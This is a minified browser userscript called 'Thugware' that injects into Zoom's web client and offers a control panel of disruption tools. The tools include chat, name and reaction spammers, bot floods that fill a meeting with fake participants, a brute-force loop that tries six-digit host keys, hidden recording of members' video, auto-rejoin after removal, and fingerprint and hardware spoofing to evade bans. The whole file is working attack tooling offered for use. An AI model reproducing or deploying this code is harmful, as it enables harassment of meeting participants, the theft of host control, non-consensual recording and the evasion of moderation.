// ==UserScript==
// @name Thugware
// @description we do a little thugging
// @version 1.0.0
// @author crackbob
// @homepage https://github.com/crackbob/Thugware
// @supportURL https://github.com/crackbob/Thugware
// @match *://*.zoom.us/*
// @grant none
// ==/UserScript==

(()=>{var k=null,R=null,v=!1;function ae(){v=!v;let e=this.hooks.whiteboard,t=e.plugins.get("followPlugin");k==null&&(k=e.publishCursor,e.publishCursor=()=>{if(!v)return k.apply(e,arguments)}),R==null&&(R=t.sendViewport,t.sendViewport=()=>{if(!v)return R.apply(e,arguments)})}var B=ae;var O={deleteCookie(e){let n=location.hostname.split(".");for(let a=0;a<n.length;a++){let i="."+n.slice(a).join(".");document.cookie=`${encodeURIComponent(e)}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/; domain=${i}`}}};function T(){O.deleteCookie("_zm_fingerprint")}function x(){let e=this;x.interval?(clearInterval(T.interval),x.interval=void 0):(x.interval=setInterval(T,1e3),T())}var M=x;function p(){let e=this;p.interval?(clearInterval(p.interval),p.interval=void 0):p.interval=setInterval(function(){(e.scope.document.getElementsByClassName("zm-btn zm-btn-legacy zm-btn--primary")?.[0]?.innerText=="Exit"||e.scope.document.getElementsByClassName("zm-btn zm-btn-legacy zm-btn--primary zm-btn__outline--blue")?.[0]?.innerText==="Leave")&&(localStorage.clear(),sessionStorage.clear(),e.scope.localStorage.clear(),e.scope.sessionStorage.clear(),e.scope.location.reload(),e.hooks.recache())},500)}var L=p;function g(){let e=this;g.interval?(clearInterval(g.interval),g.interval=void 0):g.interval=setInterval(function(){e.hooks.state.meeting.currentUser.muted&&e.actions.toggleMute(!1),e.hooks.state.meeting.currentUser.bVideoOn||e.actions.toggleVideo(!0),window.bots&&window.bots.forEach(t=>{t?.loaded&&(t.hooks.state.meeting.currentUser.muted&&t.actions.toggleMute(!1),t.hooks.state.meeting.currentUser.bVideoOn||t.actions.toggleVideo(!0))})},window.spammerSpeed)}var H=g;function U(e){return{changeUsername(t){e.dispatchSocketMessage({evt:e.packets.WS_CONF_RENAME_REQ,body:{id:e.state.meeting.currentUser.userId,dn2:btoa(t),olddn2:btoa(e.state.meeting.currentUser.displayName)}})},toggleMute(t){t==null&&(t=!e.state.meeting.currentUser.muted),e.dispatchSocketMessage({evt:e.actionPackets.USER_NODE_AUDIO_STATUS_LIST,body:{add:null,remove:null,update:[{id:e.state.meeting.currentUser.userId,muted:t}]}}),e.dispatchSocketMessage({evt:e.packets.WS_AUDIO_MUTE_REQ,body:{id:e.state.meeting.currentUser.userId,bMute:t}})},toggleHand(t){t==null&&(t=!e.state.meeting.currentUser.bRaiseHand),e.dispatchSocketMessage({evt:e.packets.WS_CONF_RAISE_LOWER_HAND_REQ,body:{id:e.state.meeting.currentUser.userId,bOn:t}})},toggleVideo(t){t==null&&(t=!e.state.meeting.currentUser.bVideoOn),t?e.findModuleFn("user start capture video")()(e.store.dispatch,e.store.getState):e.dispatchSocketMessage({evt:e.packets.WS_VIDEO_MUTE_VIDEO_REQ,body:{id:e.state.meeting.currentUser.userId,bOn:!t}})},sendReaction(t){e.dispatchSocketMessage({evt:e.packets.WS_CONF_SEND_REACTION_REQ,body:{uNodeID:e.state.meeting.currentUser.userId,strEmojiContent:t}})},requestAI(){e.dispatchSocketMessage({evt:e.packets.WS_CONF_QUERY_OP_REQ,body:{type:"reqAICStart"}})},requestScreenshare(t){e.dispatchSocketMessage({evt:e.packets.WS_SHARING_REMOTE_CONTROL_REQ,body:{id:t,bOn:!0}})},sendMessage(t,n=[],a=[],i){e.sendChatMessage({text:t,styleItems:a,mention:n},i)(e.store.dispatch,e.store.getState)}}}function j(e){let t={};return{get wpRequire(){return typeof t.wpRequire!="function"&&!e?.webpackChunkwebclient.find(n=>n[2])&&(t.wpRequire=e.webpackChunkwebclient?.push([[Symbol()],{},n=>n])),t.wpRequire},get eventBusClass(){return t.eventBusClass??=Object.values(this.findModule("getEventBus(){"))[0]},get receivePacket(){return t.receivePacket??=this.findModuleFn(".notifyCommandSocoket(")},get store(){return Object.values(e.document.getElementById("root"))[0].memoizedState.element.props.store},get whiteboard(){return Object.values(e.document.getElementById("ui-components"))[0].child.pendingProps.children.props.wb},get state(){return this.store.getState()},findModule(n){return this.wpRequire(Object.keys(this.wpRequire.m)[Object.values(this.wpRequire.m).findIndex(a=>a.toString().includes(n))])},findModuleFn(n){return Object.values(this.findModule(n)).find(a=>a.toString().includes(n))},getPacketName(n){let a=Object.values(this.packets).findIndex(i=>i==n);return Object.keys(this.packets)[a]},get sendSocketMessage(){return t.sendSocketMessage??=this.findModuleFn(".WS_AUDIO_DIALOUT_REQ:")},dispatchSocketMessage(n){return this.store.dispatch(this.sendSocketMessage(n))},get sendChatMessage(){return t.sendChatMessage??=this.findModuleFn("mention,localXmppMsgId")},get packets(){return t.packets??=this.findModule("WS_CONF_RENAME_REQ")},get actionPackets(){return t.actionPackets??=this.findModule("USER_NODE_AUDIO_STATUS_LIST:()")},get showToast(){return t.showToast??=Object.values(this.findModule("AliveToast.uniqueToast"))[0].toast},get easyStore(){return t.easyStore??=Object.values(this.findModule("easyStore=")).find(n=>n?.easyGet)},recache(){t={}}}}function K(e){let t={initialized:!1};return t.packetHandlers=[],t.onPacket=function(n){return t.packetHandlers.push(n),t.packetHandlers.length-1},t.init=function(){t.initialized=!0;let n=e.eventBusClass.getInstance().notifyCommandSocoket;e.eventBusClass.getInstance().notifyCommandSocoket=function(a){let i=!1,o={cancel:()=>{i=!0}};for(let l of t.packetHandlers)if(l(a,o),i)return;return n.call(this,a)}},t}var d=class{constructor(e){this._scope=e,this.hooks=j(this.scope),this.actions=U(this.hooks),this.packetHandler=K(this.hooks)}get scope(){return this._scope||document.getElementById("webclient")?.contentWindow||window}};var P=0;function oe(e){let t=document.createElement("iframe");t.src=meetingURL,t.style.resize="both",t.style.border="none",t.style.margin="5px",e.appendChild(t);let n=new d(t.contentWindow);return t.contentWindow.thugbot=!0,t.onload=function(){Object.values(n.hooks.findModule("webClient_meetingUqiueId:")).find(a=>a?.webClient_meetingUqiueId).webClient_meetingUqiueId=Math.random().toString(36).substring(2,7),n.loaded=!0},window.bots.push(n),{botSDK:n}}function re(){window.bots=window.bots||[];let e=this,t=prompt("how many bots?");localStorage.clear(),window.meetingURL=e.scope.location.href;let n=window.open("about:blank","Bot Panel - "+P,"width=500, height=400, left=100, top=100");P++,n.document.title="Bot Panel",n.document.body.style.backgroundColor="black";let a=document.createElement("div");a.style.display="column wrap",n.document.body.appendChild(a);for(let i=0;i<t;i++)oe(a)}var W=re;function f(e){let t=this,n=e?.moduleSettings||{},a=n.message?.trim()||"",i=n.memberName?.trim()||"";if(f.interval)return clearInterval(f.interval),f.interval=void 0,!0;a||(a=prompt("Message to spam?"));let o=t.hooks.state.attendeesList.attendeesList,l=Object.values(o).find(r=>r?.displayName==i)?.userId||0;return f.interval=setInterval(function(){t.actions.sendMessage(a,null,null,l),window.bots&&window.bots.forEach(r=>{r?.loaded&&r.actions.sendMessage(a,null,null,l)})},window.spammerSpeed),!0}var q=f;var se=0;function le(e){let t=document.createElement("iframe");t.src=meetingURL,t.style.display="none",e.appendChild(t);let n=new d(t.contentWindow);return t.contentWindow.thugbot=!0,t.onload=function(){let a=Object.values(n.hooks.findModule("webClient_meetingUqiueId:")).find(i=>i?.webClient_meetingUqiueId);a&&(a.webClient_meetingUqiueId=Math.random().toString(36).substring(2,7)),n.loaded=!0,setInterval(function(){try{let i=n.hooks.state.attendeesList.attendeesList.map(l=>({bVideoOn:!1,id:l.userId})),o={evt:n.hooks.packets.WS_CONF_ROSTER_INDICATION,body:{add:null,remove:null,update:i}};n.hooks.receivePacket({data:JSON.stringify(o)})}catch{}},3e3)},window.bots.push(n),{botSDK:n}}function de(){window.bots=window.bots||[];let e=this,t=parseInt(prompt("How many bots?"),10);localStorage.clear(),window.meetingURL=e.scope.location.href;let n=document.createElement("iframe");n.style.display="none",n.src="about:blank",document.body.appendChild(n);for(let a=0;a<t;a++)le(n.contentWindow.document.body);se++}var z=de;var C=null;function ce(){let e=this;function t(a){e.hooks.dispatchSocketMessage({evt:e.hooks.packets.WS_CONF_HOST_KEY_REQ,body:{hostKey:a}})}if(e.packetHandler.initialized||e.packetHandler.init(),C!==null){e.packetHandler.packetHandlers.splice(C),C=null;return}alert("This will probably take a LONG time, but you will be alerted with the code");let n=0;C=e.packetHandler.onPacket(function(a,i){a?.body?.bresult&&(a.body.bresult==3036?(n++,t(n.toString().padStart(6,"0")),console.log("Trying: "+n.toString().padStart(6,"0"))):alert("Found: "+n.toString().padStart(6,"0")))}),t(n.toString().padStart(6,"0"))}var F=ce;function J(){let e=Array.from(document.querySelectorAll("h1")).find(l=>l.textContent=="Join meeting");if(!e)return;let t=e.parentElement;if(!t)return;let n=t.querySelectorAll("button");if(n.length>=2)return;let a=n[0];if(!a)return;let i=a.cloneNode(!0),o=i.querySelector("*");o&&(o.textContent="Join from Browser"),i.className=i.className.replace("primary","secondary"),i.onclick=l=>{l.stopPropagation(),location.href=location.href.replace("/j/","/wc/join/")+"?ref_from=launch&fromPWA=1"},a.parentElement.appendChild(i)}function h(){let e=this;h.interval?(clearInterval(h.interval),h.interval=void 0):(h.interval=setInterval(J,1e3),J())}var V=h;function b(){let e=this,t=e.hooks.state.meeting.currentUser.bRaiseHand;b.interval?(clearInterval(b.interval),b.interval=void 0,e.actions.toggleHand(!1),window.bots&&window.bots.forEach(n=>{n?.loaded&&n.actions.toggleHand(!1)})):b.interval=setInterval(function(){t=!t,e.actions.toggleHand(t),window.bots&&window.bots.forEach(n=>{n?.loaded&&n.actions.toggleHand(t)})},1e3+window.spammerSpeed)}var Q=b;var D=!1;function ue(){D=!D;let e=this.scope.document.getElementById("notificationManager"),t=top.document.getElementById("notificationManager");D?(e&&(e.style.opacity="0"),t&&(t.style.opacity="1")):(e&&(e.style.opacity="1"),t&&(t.style.opacity="1"))}var G=ue;var E=!1,Y=null;function me(){let e=this;E=!E;let t=Object.values(e.scope.document.styleSheets).find(i=>i.ownerNode?.href?.includes("wc_meeting")),n=Object.values(t.rules).find(i=>i.selectorText?.includes("reaction-pop-up-container")),a=e.scope.document.getElementsByClassName("meeting-reaction-emoji-launcher")[0];E?(n.style.opacity="0",a.style.opacity="0"):(n.style.opacity="1",a.style.opacity="1"),e.packetHandler.initialized||e.packetHandler.init(),Y||(Y=e.packetHandler.onPacket((i,o)=>{i?.body?.update?.[0]?.bRaiseHand&&E&&i?.body?.update?.[0]&&(i.body.update[0].bRaiseHand=!1)}))}var $=me;function w(e){let t=this,a=((e?.moduleSettings||{}).names||window.namesList.join(", ")).split(",").map(o=>o.trim()).filter(Boolean);if(!a.length)return t.hooks.showToast("Add some names in the module settings (right click the button)"),!1;if(w.interval)return clearInterval(w.interval),w.interval=void 0,!0;e.moduleSettings=e.moduleSettings||{},e.moduleSettings.names=a.join(", ");let i=0;return w.interval=setInterval(()=>{i=(i+1)%a.length,t.actions.changeUsername(a[i]),window.bots&&window.bots.forEach(o=>{o?.loaded&&(i=(i+1)%a.length,o.actions.changeUsername(a[i]))})},window.spammerSpeed),!0}var X=w;function u(e){let t=this,a=((e?.moduleSettings||{}).reactions||window.reactionList.join(", ")).split(",").map(o=>o.trim()).filter(Boolean);if(!a.length)return t.hooks.showToast("Add some reactions in the module settings (right click the button)"),!1;if(u.interval)return clearInterval(u.interval),u.interval=void 0,!0;e.moduleSettings=e.moduleSettings||{},e.moduleSettings.reactions=a.join(", ");let i=0;return u.interval=setInterval(()=>{i=(i+1)%a.length,t.actions.sendReaction(a[i]),window.bots&&window.bots.forEach(o=>{o?.loaded&&(i=(i+1)%a.length,o.actions.sendReaction(a[i]))})},window.spammerSpeed),!0}var m=null,_=[];function pe(e){let t=e.render.getCanvas();_=[];let n=t.captureStream(60);m=new MediaRecorder(n,{mimeType:"video/webm; codecs=vp9"}),m.ondataavailable=a=>{a.data.size>0&&_.push(a.data)},m.onstop=()=>{let a=new Blob(_,{type:"video/webm"}),i=URL.createObjectURL(a),o=document.createElement("a");o.href=i,o.download="meeting.webm",document.body.appendChild(o),o.click(),o.remove(),URL.revokeObjectURL(i)},m.start()}function ge(){let e=this;if(m)m.stop(),m=null;else{let t=e.scope.document.getElementsByTagName("video-player");t[0]&&pe(t[0])}}var Z=ge;function S(){let e=this;S.interval?(clearInterval(S.interval),S.interval=void 0):S.interval=setInterval(function(){e.actions.requestAI(),window.bots&&window.bots.forEach(t=>{t?.loaded&&t.actions.requestAI()})},window.spammerSpeed)}var ee=S;function y(){let e=this,t=e.hooks.state.attendeesList.attendeesList.find(n=>n?.sharerOn).userId;y.interval?(clearInterval(y.interval),y.interval=void 0):y.interval=setInterval(function(){e.actions.requestScreenshare(t),window.bots&&window.bots.forEach(n=>{n?.loaded&&n.actions.requestScreenshare(t)})},window.spammerSpeed)}var te=y;var A=!1,fe=navigator.hardwareConcurrency;function he(){A=!A,A?Object.defineProperty(navigator,"hardwareConcurrency",{get:function(){return 12},configurable:!0}):Object.defineProperty(navigator,"hardwareConcurrency",{get:function(){return fe},configurable:!0})}var ne=he;var ie=`.Thugware-panel {\r
    position: fixed;\r
    width: 250px;\r
    overflow: hidden;\r
    height: 500px;\r
    border: 1px solid rgb(68, 68, 68);\r
    background-color: rgb(15 15 15 / 95%);\r
    backdrop-filter: blur(4px);\r
    color: rgb(255, 255, 255);\r
    box-shadow: rgb(0 255 10 / 35%) 0px 0px 10px;\r
    border-radius: 10px;\r
    z-index: 999999;\r
    left: 100px;\r
    top: 100px;\r
    user-select: none;\r
}\r
\r
.Thugware-header {\r
    margin: 0px;\r
    text-align: center;\r
    font-size: 35px;\r
    padding: 5px;\r
    font-weight: 700;\r
    border-bottom: rgb(41 255 0) 1px solid;\r
    color: rgb(41 255 0);\r
    text-shadow: 0px 0px 2px #00ff43, 0 0 1em #138500, 0 0 0.2em #082d00;\r
}\r
\r
.Thugware-button {\r
    position: relative;\r
    display: flex;\r
    align-items: center;\r
    justify-content: space-between;\r
    gap: 8px;\r
    overflow: visible;\r
    padding: 8px 12px;\r
    width: 100%;\r
    border: 1px solid transparent;\r
    cursor: pointer;\r
    background-color: rgb(26 26 26 / 75%);\r
    color: white;\r
    font-size: 15px;\r
    outline: none;\r
    text-align: left;\r
}\r
\r
.Thugware-settings-toggle {\r
    flex: 0 0 auto;\r
    display: inline-flex;\r
    align-items: center;\r
    justify-content: center;\r
    width: 18px;\r
    height: 18px;\r
    color: rgb(41 255 0 / 90%);\r
    font-size: 20px;\r
    line-height: 1;\r
}\r
\r
.Thugware-button-container {\r
    height: 100%;\r
    padding-bottom: 25%;\r
    overflow-y: scroll;\r
    scrollbar-color: #29ff00 #000000;\r
    scrollbar-width: thin;\r
}\r
\r
.Thugware-settings-drawer {\r
    position: static;\r
    z-index: auto;\r
    display: flex;\r
    flex-direction: column;\r
    gap: 8px;\r
    padding: 8px 0 8px 8px;\r
    box-sizing: border-box;\r
    background: rgb(0 0 0 / 55%);\r
    border: none;\r
    border-radius: 0;\r
    box-shadow: none;\r
    color: white;\r
}\r
\r
.Thugware-settings-row {\r
    display: flex;\r
    align-items: center;\r
    gap: 8px;\r
}\r
\r
.Thugware-settings-label {\r
    flex: 0 0 90px;\r
    font-size: 12px;\r
    color: rgb(220, 220, 220);\r
    text-align: left;\r
}\r
\r
.Thugware-settings-control {\r
    flex: 1;\r
    display: flex;\r
    justify-content: flex-end;\r
}\r
\r
.Thugware-settings-input {\r
    width: 100%;\r
    box-sizing: border-box;\r
    border: none;\r
    background: rgb(26 26 26 / 75%);\r
    color: white;\r
    padding: 6px 8px;\r
    resize: vertical;\r
    min-height: 32px;\r
    outline: none;\r
}\r
\r
.Thugware-settings-input[type="checkbox"] {\r
    width: auto;\r
    min-height: auto;\r
    accent-color: rgb(41 255 0);\r
}\r
\r
textarea.Thugware-settings-input {\r
    min-height: 72px;\r
}\r
\r
.Thugware-settings-empty {\r
    padding: 4px 0;\r
    color: rgb(220, 220, 220);\r
    font-size: 12px;\r
}`;function we(e){let t=document.createElement("style");t.textContent=e,document.head.appendChild(t)}we(ie);var I=class{constructor(e,t=!0){this.panel=document.createElement("div"),this.panel.className="Thugware-panel",document.body.appendChild(this.panel),this.header=document.createElement("h2"),this.header.className="Thugware-header",this.header.textContent=e,this.panel.appendChild(this.header),this.buttonContainer=document.createElement("div"),this.buttonContainer.className="Thugware-button-container",this.panel.appendChild(this.buttonContainer),this.isDragging=!1,this.offset={x:0,y:0},this.activeDrawer=null,this.initDrag(),t&&this.initToggleButton()}toggle(){this.panel.style.display==="none"?this.panel.style.display="block":this.panel.style.display="none"}initToggleButton(){let e=document.createElement("div");e.textContent="\u{1F4A3}",e.style.position="fixed",e.style.top="50px",e.style.left="0px",e.style.padding="10px 10px",e.style.backgroundColor="rgba(25, 25, 25, 0.75)",e.style.border="1px solid rgb(0 255 10)",e.style.color="#fff",e.style.borderRadius="0 5px 5px 0",e.style.cursor="pointer",e.style.zIndex="9999999",e.style.userSelect="none",e.addEventListener("click",this.toggle.bind(this));let t=!1,n=0;e.addEventListener("mousedown",function(a){t=!0,n=a.clientY-e.getBoundingClientRect().top,a.preventDefault()}),document.addEventListener("mousemove",function(a){t&&(e.style.top=`${a.clientY-n}px`)}),document.addEventListener("mouseup",function(){t=!1}),document.body.appendChild(e)}initDrag(){this.header.style.cursor="grab",this.header.addEventListener("pointerdown",e=>{this.isDragging=!0,this.offset.x=e.clientX-this.panel.getBoundingClientRect().left,this.offset.y=e.clientY-this.panel.getBoundingClientRect().top,this.header.setPointerCapture(e.pointerId),this.header.style.cursor="grabbing"}),this.header.addEventListener("pointermove",e=>{this.isDragging&&(this.panel.style.left=`${e.clientX-this.offset.x}px`,this.panel.style.top=`${e.clientY-this.offset.y}px`)}),this.header.addEventListener("pointerup",e=>{this.isDragging=!1,this.header.releasePointerCapture(e.pointerId),this.header.style.cursor="grab"})}syncSettingsToggle(e){e?.settingsToggle&&(e.settingsToggle.textContent=e.settingsDrawer?.parentElement?"\u2212":"+")}closeSettings(e=null){Array.from(this.buttonContainer.querySelectorAll(".Thugware-button")).forEach(n=>{n.settingsDrawer?.parentElement&&n.settingsDrawer.remove(),n.settingsDrawer=null,n.classList.remove("Thugware-settings-open"),this.syncSettingsToggle(n)}),e&&e.settingsDrawer?.parentElement&&(e.settingsDrawer.remove(),e.settingsDrawer=null,e.classList.remove("Thugware-settings-open"),this.syncSettingsToggle(e)),this.activeDrawer=null}openSettings(e){if(e.settingsDrawer?.parentElement){this.closeSettings(e);return}this.closeSettings();let t=e?.moduleSettingsConfig||{},n=t.fields||[],a=t.title||`${e?.innerText||"Module"} Settings`,i=document.createElement("div");i.className="Thugware-settings-drawer",n.length&&n.forEach(o=>{let l=document.createElement("div");l.className="Thugware-settings-row";let r=document.createElement("span");r.className="Thugware-settings-label",r.textContent=o.label||o.name,l.appendChild(r);let c=document.createElement("div");c.className="Thugware-settings-control";let s;o.type==="checkbox"?(s=document.createElement("input"),s.type="checkbox",s.checked=!!(e.moduleSettings?.[o.name]??o.default??!1),s.addEventListener("change",()=>{e.moduleSettings=e.moduleSettings||{},e.moduleSettings[o.name]=s.checked})):o.type==="textarea"?(s=document.createElement("textarea"),s.rows=2,s.placeholder=o.placeholder||"",s.value=e.moduleSettings?.[o.name]??o.default??"",s.addEventListener("input",()=>{e.moduleSettings=e.moduleSettings||{},e.moduleSettings[o.name]=s.value})):(s=document.createElement("input"),s.type=o.type||"text",s.placeholder=o.placeholder||"",s.value=e.moduleSettings?.[o.name]??o.default??"",s.addEventListener("input",()=>{e.moduleSettings=e.moduleSettings||{},e.moduleSettings[o.name]=s.value})),s.className="Thugware-settings-input",c.appendChild(s),l.appendChild(c),i.appendChild(l)}),e.after(i),e.settingsDrawer=i,e.classList.add("Thugware-settings-open"),this.syncSettingsToggle(e),this.activeDrawer=i}addButton(e,t,n=!1,a={}){let i=document.createElement("button");i.className="Thugware-button",i.innerText=e,i.enabled=n,i.moduleSettings={...a.defaultSettings||{}},i.moduleSettingsConfig=a,i.hasSettings=!!a?.fields?.length;function o(){i.enabled?i.style.backgroundColor="rgba(0, 194, 48, 0.85)":i.style.backgroundColor="rgb(26 26 26 / 75%)"}function l(){i.settingsToggle&&(i.settingsToggle.textContent=i.settingsDrawer?.parentElement?"\u2212":"+")}if(o(),i.hasSettings){let r=document.createElement("span");r.className="Thugware-settings-toggle",r.textContent="+",r.setAttribute("aria-hidden","true"),i.appendChild(r),i.settingsToggle=r,r.addEventListener("click",c=>{c.stopPropagation(),this.openSettings(i)})}i.addEventListener("contextmenu",r=>{r.preventDefault(),this.openSettings(i)}),i.addEventListener("click",function(r){if(r?.button!==void 0&&r.button!==0)return;let c=i.enabled;i.enabled=!i.enabled,o(),t(i)===!1&&(i.enabled=c,o())}),this.buttonContainer.appendChild(i),l()}};var N={namesList:["James","Mary","John","Patricia","Robert","Jennifer","Michael","Linda","William","Elizabeth","David","Barbara","Richard","Susan","Joseph","Jessica","Thomas","Sarah","Charles","Karen","Christopher","Nancy","Daniel","Lisa","Matthew","Margaret","Anthony","Betty","Donald","Sandra","Mark","Ashley","Paul","Dorothy","Steven","Kimberly","Andrew","Emily","Joshua","Donna","Kevin","Michelle","Brian","Carol","George","Amanda","Edward","Melissa","Ronald","Deborah","Samuel","Helen","Adam","Natalie","Diana","Peter","Victoria","Henry","Julia","Ryan","Alice","Nathan","Sophia","Isaac","Grace","Zachary","Chloe","Jesse","Megan","Gabriel","Ava","Ethan","Lily","Lucas","Scarlett","Noah","Emma","Logan","Hannah","Aiden","Samantha","Isaiah","Addison","Caleb","Nora","Charles","Katherine","Luke","Zoe","Leo","Aria","Oliver","Bella","Jackson","Aurora","Jameson","Madison","Eli","Piper","Mason","Sofia","Carter","Ellie","Dylan","Stella","Sawyer","Victoria","Theodore","Hazel","Jordan","Riley","Wyatt","Layla","Hudson","Maya","Asher","Sadie","Anthony","Aubrey","Gavin","Claire","Adrian","Luna","Chase","Eliana","Jaxon","Kinsley","Colton","Maddison","Xander","Camila","Kai","Serenity","Liam","Julia","Quinn","Vivian","Ryder","Sienna"],reactionList:["\u{1F480}","\u{1F346}","\u{1F4A9}"]};var Se=!!top?.Thugware||window?.thugbot;if(!Se){let e=new d(document.getElementById("webclient")?.contentWindow||window);window.Thugware=e,window.spammerSpeed=1;let t=new I("THUGWARE",!0);t.addButton("Hand Spammer",Q.bind(e)),t.addButton("Name Spammer",X.bind(e),!1,{title:"Name Spammer Settings",defaultSettings:{names:N.namesList.join(", ")},fields:[{name:"names",label:"Names",type:"textarea",placeholder:"comma separated names"}]}),t.addButton("Reaction Spammer",u.bind(e),!1,{title:"Reaction Spammer Settings",defaultSettings:{reactions:N.reactionList.join(", ")},fields:[{name:"reactions",label:"Reactions",type:"textarea",placeholder:"comma separated reactions"}]}),t.addButton("Auto Unmute",H.bind(e)),t.addButton("Chat Spammer",q.bind(e),!1,{title:"Chat Spammer Settings",defaultSettings:{message:"",memberName:""},fields:[{name:"message",label:"Message",type:"textarea",placeholder:"Message to spam"},{name:"memberName",label:"Member name",type:"text",placeholder:"OPTIONAL"}]}),t.addButton("Request AI Spammer",ee.bind(e)),t.addButton("Spam Screenshare Control",te.bind(e)),t.addButton("Auto Rejoin",L.bind(e)),t.addButton("Bot Meeting",W.bind(e)),t.addButton("Flood Meeting",z.bind(e)),t.addButton("Hide Notifications",G.bind(e)),t.addButton("Hide Reactions",$.bind(e)),t.addButton("Record Members",Z.bind(e)),t.addButton("Force Host Key",F.bind(e)),t.addButton("Anon Whiteboard",B.bind(e)),t.addButton("Force Web Join",V.bind(e)),t.addButton("Anti Fingerprint",M.bind(e),!0),t.addButton("Spoof Hardware",ne.bind(e)),M()}if(Array.from(document.querySelectorAll("div")).find(e=>e.textContent.trim()==="Launch Meeting")){let e=location.origin,t=location.pathname.replace("/j/","");location.href=e+"/wc/join/"+t+location.search}})();
